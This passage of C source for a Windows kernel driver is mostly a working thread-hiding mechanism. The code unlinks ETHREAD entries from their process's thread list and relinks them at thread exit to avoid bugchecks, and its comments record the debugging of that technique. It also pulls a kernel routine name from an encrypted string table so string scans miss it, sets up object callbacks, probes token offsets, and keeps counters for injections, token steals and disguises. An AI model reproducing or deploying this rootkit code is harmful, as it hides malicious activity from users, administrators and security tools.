     *   - the calling process was alive   (obguard: ctx pid=8500)
     *   - structure sizes exact           (regbuf 0x28, opbuf 0x20)
     *   - ObjectType a real POBJECT_TYPE  (deref of PsProcessType)
     *   - altitude 321000 and 327681 both denied, so the string is not it
     *
     * If this succeeds, the answer is "register at load" and the lazy path is
     * simply the wrong place for it. If it also fails, the status is about the
     * registration contents and the next step is to bisect the buffers.
     */
    {
        int obAtLoad = yghv_obguard_enable(NULL);
        char d[64];
        int k = 0;
        const char *tag = "obguard: at-load enable=";
        while (*tag && k < 50) d[k++] = *tag++;
        d[k++] = obAtLoad ? '1' : '0';
        d[k] = 0;
        yghv_trace(d);
    }
    UINT16 head = 0, entry = 0, tok = 0;
    int ok = 0;

    sys = yghv_offsets_system_process();
    if (!sys) {
        LOG_INFO("proc: no system process, probes skipped");
        return 0;
    }

    if (yghv_probe_thread_list(PsGetCurrentProcess(), &head, &entry)) {
        g_yghv_off.thread_list_head  = head;
        g_yghv_off.thread_list_entry = entry;
        g_yghv_off.derived_mask |= YGHV_OFF_TLIST;
        ok++;
        LOG_INFO("proc: thread list head=0x%x entry=0x%x", head, entry);
    }

    if (yghv_probe_token(sys, &tok)) {
        g_yghv_off.token = tok;
        g_yghv_off.derived_mask |= YGHV_OFF_TOKEN;
        ok++;
        LOG_INFO("proc: token at 0x%x", tok);
    }

    /*
     * Resolve PsGetProcessProtection by name, out of the encrypted string
     * table. No header this tree builds against declares it, and the literal
     * name must not appear in the image -- the string gate greps the binary
     * for every name in that table.
     */
    {
        WCHAR fn[YGHV_STR_MAX_CHARS];
        if (yghv_str_get_w(YGHV_SID_PSGETPROCESSPROTECTION, (unsigned short *)fn,
                           YGHV_STR_MAX_CHARS)) {
            UNICODE_STRING nm;
            RtlInitUnicodeString(&nm, fn);
            g_proc_get_prot = (yghv_get_prot_fn)(ULONG_PTR)MmGetSystemRoutineAddress(&nm);
            if (g_proc_get_prot) ok++;
        }
        RtlSecureZeroMemory(fn, sizeof(fn));
    }

    return ok;
}

static void yghv_proc_thread_cleanup(void);

void yghv_proc_cleanup(void)
{
    yghv_obguard_disable();

    /* 9.620: unregister BEFORE anything else is torn down -- the routine is in
     * this image and its address dies with it. */
    yghv_proc_notify_off();

    /* Same contract for the thread table. */
    yghv_proc_thread_cleanup();

    RtlZeroMemory(g_proc_hidden, sizeof(g_proc_hidden));
    g_proc_get_prot = NULL;
}

void yghv_proc_stats(uint64_t *out)
{
    if (!out) return;
    out[0] = (uint64_t)g_proc_ops;
    out[1] = (uint64_t)g_proc_fails;
    out[2] = (uint64_t)g_proc_freezes;
    out[3] = (uint64_t)g_proc_thaws;
    out[4] = (uint64_t)g_proc_injects;
    out[5] = (uint64_t)g_proc_hides;
    out[6] = (uint64_t)g_proc_steals;
    out[7] = (uint64_t)g_proc_terms;
}

/*
 * 9.620: the counters the client cannot reach through op 15's header.
 * Kept separate from yghv_proc_stats so the existing offsets in that header do
 * not move -- the client reads them by index, not by name.
 */
void yghv_proc_stats2(uint64_t *out)
{
    if (!out) return;
    out[0] = (uint64_t)g_proc_events;
    out[1] = (uint64_t)g_proc_forced;
    out[2] = (uint64_t)(g_proc_notify_ex ? 1 : 0);
    out[3] = (uint64_t)(g_proc_notify_ready ? 1 : 0);
    out[4] = (uint64_t)g_proc_disguises;
}


/*
 * 9.610 -- THREAD HIDING, SIXTH SHAPE: DETACH, AND PUT IT BACK WITH InsertHeadList.
 *
 * FIVE SHAPES FAILED BEFORE THIS ONE, each differently:
 *
 *   A/B  unlink under/around a spinlock          -> hang
 *   C    unlink with no lock                     -> 0x34 CACHE_MANAGER
 *   D    restore with SAVED neighbours           -> thread unkillable
 *   E    no restore at all                       -> thread unkillable
 *
 * C, D and E share one mistake, and it is not about locks: they wrote back a
 * node whose NEIGHBOURS had been captured earlier. A saved Flink/Blink is stale
 * the moment any other thread in the process exits between unlink and restore,
 * and the restore then writes into a freed or repurposed ETHREAD. That is the
 * damage 0x34 surfaced in the cache manager.
 *
 * WHAT THIS DOES INSTEAD -- what the kernel itself does:
 *
 *     InsertHeadList(head, node):
 *         node->Flink        = head->Flink
 *         node->Blink        = head
 *         head->Flink->Blink = node
 *         head->Flink        = node
 *
 * Every source it reads is CURRENT: head, and head->Flink right now. No saved
 * neighbour is involved, so nothing can be stale. The node returns at the HEAD
 * of the ring instead of its original position; no consumer of ThreadListHead
 * depends on order.
 *
 * WHAT SHAPE E GOT WRONG, AND WHY THIS IS DIFFERENT. In shape E the node was
 * simply absent while PspExitThread walked the list, and that routine has no
 * branch for "I am not in my own list" -- it does not crash, it never finishes.
 * Here the exit-notify callback puts the node back BEFORE that walk happens,
 * at a position the walk will certainly reach.
 *
 * THE MECHANISM HAS TO BE THIS ONE. The bring-back has to run inside the exit
 * path, because that is the only instant where the thread is simultaneously
 * still alive and already doomed. PsSetCreateThreadNotifyRoutine gives exactly
 * that, and the trace below states the ordering this depends on, measured:
 *
 *     PspCallThreadNotifyRoutines(create == FALSE)   <- we put it back here
 *     KeTerminateThread                              <- kernel unlinks it here
 *
 * If that order is ever reversed on some build, the callback cannot help and
 * the trace will say the slot was already gone -- see the two counters.
 *
 * WHY THE DETACH HALF CANNOT USE THE POOL OR THE SAVED-NEIGHBOUR IDIOM:
 *   - never self-link a removed member. PspExitThread treats a self-referential
 *     node as corruption (0x139, three times). Only a list HEAD may be its own
 *     Flink/Blink. A removed member keeps pointing at its former neighbours.
 *   - validate BEFORE the __try that writes. yghv_p_write64 checks canonical +
 *     aligned + faults safely, one write per attempt.
 */

#define YGHV_PROC_MAX_HIDDEN_THREADS 16
static struct {
    ULONG       tid;
    ULONG       pid;               /* owner at hide time -- see the reaper */
    uint64_t    owner;             /* the PEPROCESS identity we saw, no ref held */
    uint64_t    self;              /* the object reference we hold */
    PLIST_ENTRY node;              /* &ETHREAD.ThreadListEntry */
    PLIST_ENTRY head;              /* &EPROCESS.ThreadListHead of the owner */
    int         used;
} g_hidden_threads[YGHV_PROC_MAX_HIDDEN_THREADS];

/* Two counters that make the failure mode observable instead of silent. */
static volatile LONG64 g_thread_hide_attempts;
static volatile LONG64 g_thread_hide_released;   /* exit callback put it back */

/* Address of a field inside an object, without touching the field. */
#define YGHV_AT(p, off)  ((PLIST_ENTRY)((PUCHAR)(p) + (off)))

/*
 * 9.613 -- SLOTS LEASE, THEY DO NOT OWN. A STALE SLOT MUST BE RECLAIMABLE.
 *
 * Measured, and it took eighteen cycles to say so: hide a thread, then
 * force-kill its process. The exit notify routine never fires for that thread
 * (it is the one thread the teardown walk is stuck on), so nothing returns the
 * node, nothing drops the reference, and the slot stays claimed forever. The
 * sixteenth such kill made op14 answer "table is full" for the rest of the
 * boot -- a permanent, silent loss of a feature, from a condition any caller
 * can reach by accident.
 *
 * 9.613b -- AND "IS THE THREAD TERMINATING" IS THE WRONG QUESTION.
 *
 * That was the first reaper's test, and the table still filled up: a
 * force-killed owner never marks the thread we hid as terminating, because
 * termination walks the very list we took the node out of. The one thread the
 * kernel never gets round to flagging is exactly the one we touched.
 *
 * The question that does have an answer is whether the OWNING PROCESS is gone.
 * Process teardown does not depend on our node. Identity is checked rather than
 * assumed: the pid is looked up and the PEPROCESS it yields must be the same
 * object we saw at hide time, so a recycled pid cannot make a live lease look
 * dead.
 *
 * THE REAPER DELIBERATELY DOES NOT TOUCH THE RING. The obvious move -- run the
 * same reattach the exit callback would have run -- was rejected on an argument,
 * not on caution: writing InsertHeadList requires reading EPROCESS.
 * ThreadListHead, and we hold no reference to the PROCESS, so a torn-down owner
 * hands us a head pointer into freed memory and "it validated" is not the same
 * as "it is still mapped". The ring write buys nothing either: a thread whose
 * owner is gone is not walked again. What must not leak is the object
 * reference, and dropping that is safe for every slot.
 */
static volatile LONG64 g_thread_hide_reaped;

static void yghv_thread_reattach_locked(int slot, uint64_t *ref_out);

/*
 * Called with the lock held. Writes the references it took over into refs[] and
 * returns how many slots it released; the CALLER drops the references outside
 * the lock.
 */
/*
 * 9.613c -- THE VERDICT NEEDS PASSIVE_LEVEL, SO IT IS NOT TAKEN UNDER THE LOCK.
 *
 * The first reaper asked PsLookupProcessByProcessId while holding
 * g_hidden_threads_lock. That routine is PASSIVE_LEVEL; a spinlock runs the
 * caller at DISPATCH_LEVEL; the call is therefore a bugcheck waiting for the
 * first caller, and it would have looked like "the reaper does nothing" right up
 * to the moment it looked like something much worse.
 *
 * So the question is split from the answer:
 *
 *   verdict  -- pure, lock-free, PASSIVE_LEVEL, decides about ONE (self, pid,
 *               owner) triple handed to it by value.
 *   reap     -- under the lock, and it re-checks that the slot still holds the
 *               SAME object the verdict was about. A slot recycled between the
 *               probe and the lock compares unequal and is left alone.
 *
 * Reading the table without the lock is deliberate: the only fields involved are
 * word-sized and written while the slot is unused, so a torn read can only
 * produce a pair that fails the identity re-check under the lock.
 */
static int yghv_thread_verdict(uint64_t self, ULONG pid, uint64_t owner)
{
    PEPROCESS proc = NULL;
    int dead;

    if (!self) return 1;

    /*
     * No pid recorded means the question cannot be asked, so the answer is "not
     * dead". Guessing here would be worse than the leak: a wrongly reaped slot
     * drops the reference to a LIVE hidden thread, and that thread's node stays
     * out of its ring with nothing left to put it back -- precisely the state
     * the exit callback exists to prevent.
     */
    if (!pid) return 0;

    if (PsIsThreadTerminating((PETHREAD)(ULONG_PTR)self)) return 1;

    if (!NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc)))
        return 1;                            /* the owner is gone */

    dead = ((uint64_t)(ULONG_PTR)proc != owner) ||
           (PsGetProcessExitStatus(proc) != STATUS_PENDING);
    ObDereferenceObject(proc);
    return dead;
}

/* One slot, from a lock-free snapshot. PASSIVE_LEVEL only. */
static int yghv_thread_slot_dead(int i)
{
    if (!g_hidden_threads[i].used) return 0;
    return yghv_thread_verdict(g_hidden_threads[i].self,
                               g_hidden_threads[i].pid,
                               g_hidden_threads[i].owner);
}

/* What the lock-free pass decided, and about which object. */
typedef struct {
    uint64_t self;
    int      dead;
} YGHV_SLOT_VERDICT;

static void yghv_thread_probe(YGHV_SLOT_VERDICT *v)
{
    int i;
    for (i = 0; i < YGHV_PROC_MAX_HIDDEN_THREADS; i++) {
        v[i].self = g_hidden_threads[i].self;
        v[i].dead = yghv_thread_slot_dead(i);
    }
}

/*
 * Called with the lock held. Releases every slot whose verdict says dead AND
 * whose object is still the one the verdict was about. Writes the references it
 * took over into refs[]; the CALLER drops them outside the lock.
 */
static int yghv_thread_reap_locked(const YGHV_SLOT_VERDICT *v,
                                   uint64_t *refs, int cap, int *n_out)
{
    int i, freed = 0, n = 0;

    for (i = 0; i < YGHV_PROC_MAX_HIDDEN_THREADS; i++) {
        uint64_t ref;

        if (!v || !v[i].dead) continue;
        if (!g_hidden_threads[i].used) continue;
        if (g_hidden_threads[i].self != v[i].self) continue;   /* recycled */

        ref = g_hidden_threads[i].self;
        g_hidden_threads[i].used  = 0;
        g_hidden_threads[i].self  = 0;
        g_hidden_threads[i].owner = 0;
        g_hidden_threads[i].pid   = 0;
        g_hidden_threads[i].node  = NULL;
        g_hidden_threads[i].head  = NULL;
        g_hidden_threads[i].tid   = 0;

        g_thread_hide_reaped++;
        freed++;
        if (ref) {
            if (refs && n < cap) refs[n++] = ref;
            else ObDereferenceObject((PETHREAD)(ULONG_PTR)ref);
        }
    }

    if (n_out) *n_out = n;
    return freed;
}

/*
 * Detach one node from its ring. Returns 1 when THIS call removed it, 0 when it
 * was not linked (someone else already did), and leaves the node pointing at its
 * former neighbours -- never at itself.
 *
 * The re-check under the lock is the ordering fix 9.608e identified: two writers
 * on one node was the real cause of the 0x34, not the lock shape.
 */
static int yghv_thread_detach_locked(int slot)
{
    PLIST_ENTRY node = g_hidden_threads[slot].node;
    /*
     * 9.620: read into uint64_t, not into PLIST_ENTRY.
     *
     * yghv_p_read64 takes uint64_t *; passing a PLIST_ENTRY * punned the type
     * and clang-cl warned on both reads. The warning is right even though the
     * sizes agree: a pointer read through the wrong type is exactly the kind of
     * thing that stays correct until someone changes the field.
     */
    uint64_t f_v = 0, b_v = 0, back = 0;
    PLIST_ENTRY flink, blink;

    if (!g_hidden_threads[slot].used || !node) return 0;

    if (!yghv_p_read64((uint64_t)(ULONG_PTR)node, &f_v))      return 0;
    if (!yghv_p_read64((uint64_t)(ULONG_PTR)node + 8, &b_v))  return 0;

    flink = (PLIST_ENTRY)(ULONG_PTR)f_v;
    blink = (PLIST_ENTRY)(ULONG_PTR)b_v;

    /* Already out? Then this call must not write anything. */
    if (!flink || !blink) return 0;
    if (flink == node || blink == node) return 0;

    /* The ring has to agree that we are in it, or the removal corrupts it. */
    if (!yghv_p_read64((uint64_t)(ULONG_PTR)flink + 8, &back)) return 0;
    if (back != (uint64_t)(ULONG_PTR)node) return 0;

    if (!yghv_p_write64((uint64_t)(ULONG_PTR)blink, (uint64_t)(ULONG_PTR)flink)) return 0;
    if (!yghv_p_write64((uint64_t)(ULONG_PTR)flink + 8, (uint64_t)(ULONG_PTR)blink)) return 0;

    return 1;
}

/*
 * Put one node back at the head of its ring. MUST be called with the lock held;
 * ref_out receives the reference for the caller to drop OUTSIDE the lock.
 *
 * Deliberately does NOT use any saved neighbour -- see the header.
 */
static void yghv_thread_reattach_locked(int slot, uint64_t *ref_out)
{
    if (ref_out) *ref_out = 0;
    if (!g_hidden_threads[slot].used) return;

    if (g_hidden_threads[slot].node && g_hidden_threads[slot].head) {
        uint64_t headF, nodeA, back;

        nodeA = (uint64_t)(ULONG_PTR)g_hidden_threads[slot].node;
        if (yghv_p_read64((uint64_t)(ULONG_PTR)g_hidden_threads[slot].head, &headF)) {
            /* InsertHeadList, inlined: every source is read NOW. */
            if (headF && headF != nodeA &&
                yghv_p_read64(headF + 8, &back) &&
                (uint64_t)(ULONG_PTR)back == (uint64_t)(ULONG_PTR)g_hidden_threads[slot].head) {
                if (yghv_p_write64(nodeA, headF) &&
                    yghv_p_write64(nodeA + 8, (uint64_t)(ULONG_PTR)g_hidden_threads[slot].head) &&
                    yghv_p_write64(headF + 8, nodeA) &&
                    yghv_p_write64((uint64_t)(ULONG_PTR)g_hidden_threads[slot].head, nodeA)) {
                    InterlockedIncrement64(&g_thread_hide_released);
                }
            }
        }
    }

    if (ref_out) *ref_out = g_hidden_threads[slot].self;
    g_hidden_threads[slot].used  = 0;
    g_hidden_threads[slot].node  = NULL;
    g_hidden_threads[slot].head  = NULL;
    g_hidden_threads[slot].self  = 0;
    g_hidden_threads[slot].owner = 0;
    g_hidden_threads[slot].pid   = 0;
    g_hidden_threads[slot].tid   = 0;
}

/*
 * PsSetCreateThreadNotifyRoutine, create == FALSE. Fires inside PspExitThread
 * BEFORE KeTerminateThread unlinks the thread -- the only instant where putting
 * the node back is both possible and useful.
 */
static VOID yghv_proc_thread_notify(HANDLE ProcessId, HANDLE ThreadId, BOOLEAN Create)
{
    ULONG tid;
    int i;
    KIRQL old;
    uint64_t ref = 0;

    if (Create) return;
    tid = (ULONG)(ULONG_PTR)ThreadId;
    (void)ProcessId;
    if (!g_hidden_threads_lock_ready) return;

    KeAcquireSpinLock(&g_hidden_threads_lock, &old);
    for (i = 0; i < YGHV_PROC_MAX_HIDDEN_THREADS; i++) {
        if (g_hidden_threads[i].used && g_hidden_threads[i].tid == tid) {
            yghv_thread_reattach_locked(i, &ref);
            break;
        }
    }
    KeReleaseSpinLock(&g_hidden_threads_lock, old);

    if (ref) ObDereferenceObject((PETHREAD)(ULONG_PTR)ref);
}

/* Unregister before the image can disappear -- a callback outliving its driver
 * is 0xCE, measured. */
void yghv_proc_thread_notify_off(void)
{
    /* 9.664: same reason as the thread hook -- remove before the code can go. */
    if (g_image_notify_on) {
        (void)PsRemoveLoadImageNotifyRoutine(yghv_proc_image_notify);
        g_image_notify_on = 0;
    }
    if (g_hidden_threads_lock_ready) {
        (void)PsRemoveCreateThreadNotifyRoutine(yghv_proc_thread_notify);
        g_hidden_threads_lock_ready = 0;
    }
}

static void yghv_proc_thread_cleanup(void)
{
    int i;
    KIRQL old;
    uint64_t refs[YGHV_PROC_MAX_HIDDEN_THREADS];
    YGHV_SLOT_VERDICT verdict[YGHV_PROC_MAX_HIDDEN_THREADS];
    int n = 0;
    int live = 0;

    if (!g_hidden_threads_lock_ready) return;

    /* Verdict before the lock, for the same reason as the reaper (9.613c). */
    yghv_thread_probe(verdict);

    KeAcquireSpinLock(&g_hidden_threads_lock, &old);
    for (i = 0; i < YGHV_PROC_MAX_HIDDEN_THREADS; i++) {
        uint64_t ref = 0;
        if (!g_hidden_threads[i].used) continue;

        /*
         * 9.613 -- unload must not write into a dead owner's ring.
         *
         * The old version reattached every slot unconditionally. For a slot
         * whose owner is gone, ThreadListHead lives in a torn-down EPROCESS (we
         * hold no process reference), so the InsertHeadList would write through
         * a head pointer we can no longer prove is mapped. Put back only what is
         * still alive; release the reference either way -- an unload that leaks
         * a reference keeps the ETHREAD, and with it our own image, from ever
         * being unloadable.
         *
         * Dead is decided by the same predicate the reaper uses, for the same
         * measured reason: "is the thread terminating" is false forever for the
         * thread we hid, so asking it here would write into rings that are gone.
         */
        if (verdict[i].dead && verdict[i].self == g_hidden_threads[i].self) {
            ref = g_hidden_threads[i].self;
            g_hidden_threads[i].used  = 0;
            g_hidden_threads[i].self  = 0;
            g_hidden_threads[i].owner = 0;
            g_hidden_threads[i].pid   = 0;
        } else {
            live++;
            yghv_thread_reattach_locked(i, &ref);
        }

        if (ref && n < YGHV_PROC_MAX_HIDDEN_THREADS) refs[n++] = ref;
        else if (ref) ObDereferenceObject((PETHREAD)(ULONG_PTR)ref);
    }
    RtlZeroMemory(g_hidden_threads, sizeof(g_hidden_threads));
    KeReleaseSpinLock(&g_hidden_threads_lock, old);

    for (i = 0; i < n; i++) ObDereferenceObject((PETHREAD)(ULONG_PTR)refs[i]);
    (void)live;
}

/*
 * 9.608 -- THREAD UNLINKING IS REFUSED BY DEFAULT.
 *
 * MEASURED: 0x139 KERNEL_SECURITY_CHECK_FAILURE, subcode 3
 * (CORRUPT_LIST_ENTRY), stack:
 *
 *     nt!KiRaiseSecurityCheckFailure
 *     nt!KeTerminateThread+0x31f
 *     nt!PspExitThread
 *     nt!NtTerminateProcess
 *
 * A thread was hidden, the process exited, and the thread's own teardown found
 * its ThreadListEntry self-linked (Flink == Blink == &node) and raised the
 * list-integrity failure. That is deterministic, not a race: hiding a thread
 * and letting it exit kills the machine every time.
 *
 * WHY A PATCH DOES NOT FIX IT. Two separate reasons, and the second is the one
 * that matters:
 *
 *   1. Self-linking a REMOVED MEMBER is wrong. The "Flink = Blink = self"
 *      idiom is for a list HEAD that must remain a valid empty list. A member
 *      that has been taken out must not be left self-referential, because its
 *      own removal path walks that pointer.
 *
 *   2. Even with the links left sane, a live ETHREAD cannot be kept unlinked.
 *      KeTerminateThread, the scheduler, and PspCidTable all expect it to be
 *      reachable. There is no supported way to hide a thread that may exit
 *      while hidden -- and "may exit" is every thread.
 *
 * This tree already reached the same conclusion for the EPROCESS case
 * (ISSUES.md: the unlink "costs more than the window it closes"). Repeating
 * the mistake on ETHREAD cost five bugchecks to learn.
 *
 * SO: refuse, and say so. 9.507 did exactly this for mem-bp dr when it could
 * not be made to work, and the reason it is the right pattern is that a
 * feature which answers STATUS_NOT_IMPLEMENTED is VISIBLE, while one that
 * bugchecks on a routine thread exit is not.
 *
 * The implementation was DELETED, not merely gated. A #ifdef keeps the bug in
 * the tree and turns it into a footgun: one build flag and the machine starts
 * bugchecking on every process exit. There is no version of this code that is
 * safe to compile, because the defect is in the kernel contract, not in our
 * handling of it.
 */
/*
 * 9.608d -- op14: THREAD MUTATION IS REFUSED; THE OP STAYS AND REPORTS WHY.
 *
 * Three shapes were tried on this machine and all three failed differently:
 *
 *   A. unlink inside a spinlock, MmIsAddressValid inside
 *        -> the op never returned (DISPATCH_LEVEL cannot service the fault)
 *   B. MmIsAddressValid outside, unlink inside the lock
 *        -> the op never returned
 *   C. validation and unlink both outside the lock
 *        -> 0x34 CACHE_MANAGER, P1 = 0x522 (CcGetVirtualAddress assert)
 *
 * Different failure each time is the finding, not bad luck. Windows maintains
 * the thread list under its own lock and its own invariants; a third party
 * writing it without that lock is a race by construction, and the damage
 * surfaces wherever that list is next walked (the cache manager, in run C).
 *
 * 9.610 -- THE SIXTH SHAPE IS NOW THE REAL ONE. WHAT CHANGED AND WHY.
 *
 * Shape C failed for a reason the first three rounds did not see: TWO WRITERS
 * on one node, not a bad lock. hide() recorded the slot before unlinking, the
 * thread exited inside that window, the exit callback relinked a node that had
 * never been unlinked, and hide() then removed it from a ring that no longer
 * pointed at it. The ordering is now:
 *
 *     hide  : confirm slot free -> claim it -> DETACH -> confirm it worked
 *     exit  : put back with InsertHeadList (current values only), drop ref
 *     unhide: same, and it is a no-op when the exit callback got there first
 *
 * Shape D and E failed for a different reason: absent node during
 * PspExitThread's walk. That is what the callback above exists to prevent.
 *
 * So op14 answers with what it actually did. The failure code is still here
 * because "hide a thread that is already exiting" is a real case and the caller
 * must be able to branch on it instead of reading a bare 0.
 */
#define YGHV_PROC_E_THREAD_HIDE_UNSAFE  0xE001u   /* could not be done, reason in q3 */
#define YGHV_PROC_E_THREAD_GONE         0xE002u   /* already terminating/unlinked */

static NTSTATUS yghv_proc_hide_thread(UINT64 *out, ULONG tid, int hide)
{
    PETHREAD thread = NULL;
    NTSTATUS st;

    if (!out) return STATUS_INVALID_PARAMETER;

    /*
     * The read-only answer first: report what the thread is, whether or not a
     * caller wanted to change it. This is the half that can be given safely and
     * it is what a diagnostic actually needs.
     */
    st = PsLookupThreadByThreadId((HANDLE)(ULONG_PTR)tid, &thread);
    if (!NT_SUCCESS(st)) {
        out[0] = 0;
        out[1] = (UINT64)(ULONG)st;
        out[2] = tid;
        return STATUS_SUCCESS;
    }

    if (hide) {
        /* The real detach. See the block above for the ordering this obeys. */
        ULONG_PTR tproc, opid = 0;
        PLIST_ENTRY node, head;
        int slot = -1, i, removed = 0, why = 0;
        KIRQL old;
        NTSTATUS out_st = STATUS_SUCCESS;
        uint64_t ref = 0;

        if (!g_hidden_threads_lock_ready) {
            ObDereferenceObject(thread);
            out[0] = 0; out[1] = (UINT64)YGHV_PROC_E_THREAD_HIDE_UNSAFE;
            out[2] = tid; out[3] = 1;             /* reason: no exit hook */
            return STATUS_SUCCESS;
        }
        if (!YGHV_OFF_OK(YGHV_OFF_TLIST) || !g_yghv_off.thread_list_entry ||
            !g_yghv_off.thread_list_head || !g_yghv_off.thread_process) {
            ObDereferenceObject(thread);
            out[0] = 0; out[1] = (UINT64)YGHV_PROC_E_THREAD_HIDE_UNSAFE;
            out[2] = tid; out[3] = 2;             /* reason: offsets not derived */
            return STATUS_SUCCESS;
        }

        /*
         * A thread that is already on its way out must not be touched: the exit
         * callback is about to run, and hiding it would leave the node absent
         * during the very walk this design exists to protect.
         */
        if (PsIsThreadTerminating(thread)) {
            ObDereferenceObject(thread);
            out[0] = 0; out[1] = (UINT64)YGHV_PROC_E_THREAD_GONE;
            out[2] = tid; out[3] = 3;             /* reason: terminating */
            return STATUS_SUCCESS;
        }

        tproc = *(ULONG_PTR *)((PUCHAR)thread + g_yghv_off.thread_process);
        if (!tproc) {
            ObDereferenceObject(thread);
            out[0] = 0; out[1] = (UINT64)YGHV_PROC_E_THREAD_HIDE_UNSAFE;
            out[2] = tid; out[3] = 4;             /* reason: owner not readable */
            return STATUS_SUCCESS;
        }

        /*
         * NEVER THE SYSTEM PROCESS. Measured: op14 accepted tid 4:12 (a System
         * worker) and reported success. Nothing in the ring disagreed -- it
         * really was unlinked -- which is exactly the problem: System threads
         * are the ones whose absence stops other things from making progress,
         * and there is no diagnostic value in hiding them because process
         * enumeration never lists them in the first place.
         *
         * A refusal with a reason code is a feature here, not a hole in the
         * surface: the caller learns why, and the machine keeps running.
         */
        if (YGHV_OFF_OK(YGHV_OFF_PID) && g_yghv_off.unique_process_id) {
            opid = *(ULONG_PTR *)((PUCHAR)(ULONG_PTR)tproc +
                                  g_yghv_off.unique_process_id);
            if (opid <= 4) {
                ObDereferenceObject(thread);
                out[0] = 0; out[1] = (UINT64)YGHV_PROC_E_THREAD_HIDE_UNSAFE;
                out[2] = tid; out[3] = 7;         /* reason: system process */
                return STATUS_SUCCESS;
            }
        }

        node = YGHV_AT(thread, g_yghv_off.thread_list_entry);
        head = YGHV_AT((PVOID)tproc, g_yghv_off.thread_list_head);

        InterlockedIncrement64(&g_thread_hide_attempts);

        /*
         * 9.613 -- REAP THE DEAD LEASES FIRST, IN THEIR OWN PASS.
         *
         * A force-killed owner leaves its slot claimed forever: the exit notify
         * routine runs for every thread EXCEPT the one whose node the teardown
         * walk is stuck on, and that is exactly the thread we hid. Measured over
         * eighteen kill cycles -- after the sixteenth, op14 answered "table is
         * full" for the rest of the boot and never recovered. A permanent,
         * silent loss of the feature, reachable by any caller by accident.
         *
         * The pass is separate from the claim because it drops object
         * references, and ObDereferenceObject has no business running inside a
         * spinlock. Reaping before claiming also keeps the refusal honest: a
         * "full" answer now means sixteen LIVE leases, not sixteen stale ones.
         */
        {
            uint64_t reap_refs[YGHV_PROC_MAX_HIDDEN_THREADS];
            YGHV_SLOT_VERDICT verdict[YGHV_PROC_MAX_HIDDEN_THREADS];
            int reap_n = 0;

            /* Verdict at PASSIVE_LEVEL, then the lock, then the drops. */
            yghv_thread_probe(verdict);
            KeAcquireSpinLock(&g_hidden_threads_lock, &old);
            (void)yghv_thread_reap_locked(verdict, reap_refs,
                                          YGHV_PROC_MAX_HIDDEN_THREADS, &reap_n);
            KeReleaseSpinLock(&g_hidden_threads_lock, old);

            for (i = 0; i < reap_n; i++)
                ObDereferenceObject((PETHREAD)(ULONG_PTR)reap_refs[i]);
        }

        /*
         * Claim the slot BEFORE the detach, which is the order 9.608e proved is
         * required: an exit that lands inside the window then finds a slot that
         * is already claimed, sees a node that is still linked, and puts it back
         * as a no-op instead of relinking something it never removed.
         */
        KeAcquireSpinLock(&g_hidden_threads_lock, &old);
        for (i = 0; i < YGHV_PROC_MAX_HIDDEN_THREADS; i++) {
            if (!g_hidden_threads[i].used) { slot = i; break; }
        }
        if (slot < 0) {
            /* The pass above just reaped everything reapable, so all sixteen
             * leases belong to threads that are still alive. Refuse. */
            KeReleaseSpinLock(&g_hidden_threads_lock, old);
            ObDereferenceObject(thread);
            out[0] = 0; out[1] = (UINT64)YGHV_PROC_E_THREAD_HIDE_UNSAFE;
            out[2] = tid; out[3] = 5;             /* reason: table full */
            return STATUS_SUCCESS;
        }
        g_hidden_threads[slot].tid   = tid;
        g_hidden_threads[slot].pid   = (ULONG)opid;
        g_hidden_threads[slot].owner = (uint64_t)(ULONG_PTR)tproc;
        g_hidden_threads[slot].self  = (uint64_t)(ULONG_PTR)thread;
        g_hidden_threads[slot].node  = node;
        g_hidden_threads[slot].head  = head;
        g_hidden_threads[slot].used  = 1;

        /* The reference is held for the slot's lifetime and released exactly
         * once, in unhide, the exit callback, or cleanup. Releasing it here was
         * the 0x18 use-after-free (9.608). */
        removed = yghv_thread_detach_locked(slot);
        if (!removed) {
            /* Not linked (or the ring disagreed). Give the slot back. */
            g_hidden_threads[slot].used = 0;
            g_hidden_threads[slot].node = NULL;
            g_hidden_threads[slot].head = NULL;
            g_hidden_threads[slot].self = 0;
            g_hidden_threads[slot].tid  = 0;
            why = 6;                              /* reason: node not in a ring */
        }
        KeReleaseSpinLock(&g_hidden_threads_lock, old);

        if (!removed) {
            ObDereferenceObject(thread);
            out[0] = 0; out[1] = (UINT64)YGHV_PROC_E_THREAD_GONE;
            out[2] = tid; out[3] = (UINT64)why;
            return STATUS_SUCCESS;
        }

        InterlockedIncrement64(&g_proc_hides);
        out[0] = 1;
        out[1] = 0;
        out[2] = tid;
        out[3] = (UINT64)g_thread_hide_released;  /* how many the exit path has returned */
        (void)ref; (void)out_st;
        return STATUS_SUCCESS;
    }

    /*
     * hide == 0: if this tid is in the table it is a real unhide; otherwise the
     * read-only query. Both are useful and the caller says which it wants by
     * having hidden the thread or not.
     */
    {
        int i, found = -1, dead = 0;
        KIRQL old;
        uint64_t ref = 0;
        YGHV_SLOT_VERDICT verdict[YGHV_PROC_MAX_HIDDEN_THREADS];

        if (g_hidden_threads_lock_ready) {
            /* Verdict before the lock: PsLookupProcessByProcessId is
             * PASSIVE_LEVEL (9.613c). */
            yghv_thread_probe(verdict);

            KeAcquireSpinLock(&g_hidden_threads_lock, &old);
            for (i = 0; i < YGHV_PROC_MAX_HIDDEN_THREADS; i++) {
                if (g_hidden_threads[i].used && g_hidden_threads[i].tid == tid) {
                    found = i; break;
                }
            }
            if (found >= 0) {
                /*
                 * 9.613b -- AN UNHIDE OF A DEAD OWNER IS NOT A RESTORE.
                 *
                 * Measured in experiment B: hide, force-kill, then unhide, and
                 * the client said "restored" while the only thing that happened
                 * was a node being pushed back onto a process object that had
                 * already exited. Writing there is also not safe -- ThreadListHead
                 * lives in the torn-down EPROCESS we hold no reference to -- so a
                 * dead owner is cleaned out without a ring write, and the answer
                 * says so instead of borrowing the word "restored".
                 */
                dead = verdict[found].dead &&
                       verdict[found].self == g_hidden_threads[found].self;
                if (dead) {
                    ref = g_hidden_threads[found].self;
                    g_hidden_threads[found].used  = 0;
                    g_hidden_threads[found].self  = 0;
                    g_hidden_threads[found].owner = 0;
                    g_hidden_threads[found].pid   = 0;
                    g_hidden_threads[found].node  = NULL;
                    g_hidden_threads[found].head  = NULL;
                    g_hidden_threads[found].tid   = 0;
                    InterlockedIncrement64(&g_thread_hide_reaped);
                } else {
                    yghv_thread_reattach_locked(found, &ref);
                }
            }
            KeReleaseSpinLock(&g_hidden_threads_lock, old);
        }
        if (found >= 0) {
            if (ref) ObDereferenceObject((PETHREAD)(ULONG_PTR)ref);
